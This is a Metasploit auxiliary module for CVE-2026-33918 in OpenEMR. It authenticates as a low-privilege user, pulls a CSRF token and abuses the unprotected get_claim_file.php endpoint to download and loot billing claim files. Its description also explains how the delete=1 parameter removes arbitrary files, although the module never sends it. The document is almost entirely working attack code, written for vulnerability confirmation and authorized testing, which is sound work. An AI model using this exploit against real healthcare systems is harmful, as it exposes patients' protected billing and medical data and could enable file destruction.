##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 Claim File Download Missing Authorization',
        'Description' => %q{
          Missing authorization (CWE-862) in interface/billing/get_claim_file.php in OpenEMR
          prior to 8.0.0.3. The handler verifies only a CSRF token and has no AclMain/ACL check
          (the fix adds the acct/eob|bill ACL). Any authenticated user, including a non-billing
          low-priv account, can download x12 claim files by name from the site edi directory
          (and with delete=1 unlink arbitrary files). This module confirms the flaw read-only as
          a low-priv user: it submits a valid CSRF token and a key, and confirms the billing
          handler executed with no ACL denial. When KEY names an existing claim file, the file
          content is disclosed and looted; the destructive delete=1 flag is never sent.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-33918']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'The OpenEMR username (low-priv, non-billing)', 'lowpriv']),
        OptString.new('PASSWORD', [true, 'The OpenEMR password', '']),
        OptString.new('SITE', [true, 'The OpenEMR site ID', 'default']),
        OptString.new('KEY', [true, 'Claim file name to request from the edi directory', 'AMNDR33918.txt'])
      ]
    )
  end

  def run
    cookie = do_login
    return if cookie.nil?

    token = get_csrf(cookie)
    if token.to_s.empty?
      print_error('Could not obtain csrf_token_form')
      return
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'billing', 'get_claim_file.php'),
      'cookie' => cookie,
      'vars_get' => { 'site' => datastore['SITE'], 'csrf_token_form' => token, 'key' => datastore['KEY'] }
    )
    unless res
      print_error('No response from get_claim_file.php')
      return
    end

    body = res.body.to_s
    low = body.downcase
    acl_denied = ['not authori', 'access denied', 'login_screen', 'csrf'].any? { |m| low.include?(m) }
    # The billing handler itself emits this string when the file is absent - proof the handler ran.
    handler_ran = body.include?('could not be accessed') || res.code == 200

    print_status("GET get_claim_file.php key=#{datastore['KEY']} as '#{datastore['USERNAME']}' -> HTTP #{res.code}")
    print_status("handler_executed=#{handler_ran}, acl_denied=#{acl_denied}")

    if acl_denied
      print_error('Request was denied (auth/CSRF) - not confirmed')
      return
    end

    unless handler_ran
      print_error('Handler did not clearly execute - not confirmed')
      return
    end

    if body.include?('could not be accessed')
      print_good('CVE-2026-33918 confirmed - the billing claim-file handler executed for a ' \
                 'non-billing low-priv user with no ACL check (file-absent branch reached). ' \
                 'Supply KEY of an existing claim file to disclose its content.')
    else
      print_good('CVE-2026-33918 confirmed - a non-billing low-priv user downloaded a claim file ' \
                 'via an endpoint with no ACL check (CSRF-only).')
      loot = store_loot('openemr.claim_file', 'text/plain', rhost, body, datastore['KEY'],
                        'OpenEMR claim file disclosed (CVE-2026-33918)')
      print_good("Claim file content saved to: #{loot}")
    end
    report_vuln(host: rhost, port: rport, name: name, refs: references,
                info: 'get_claim_file.php missing authorization (CSRF-only, no ACL)')
  end

  def get_csrf(cookie)
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'finder', 'dynamic_finder.php'),
      'cookie' => cookie,
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return '' unless res

    body = res.body.to_s
    if (m = body.match(/name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/i))
      return m[1]
    end
    if (m = body.match(/value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/i))
      return m[1]
    end

    ''
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
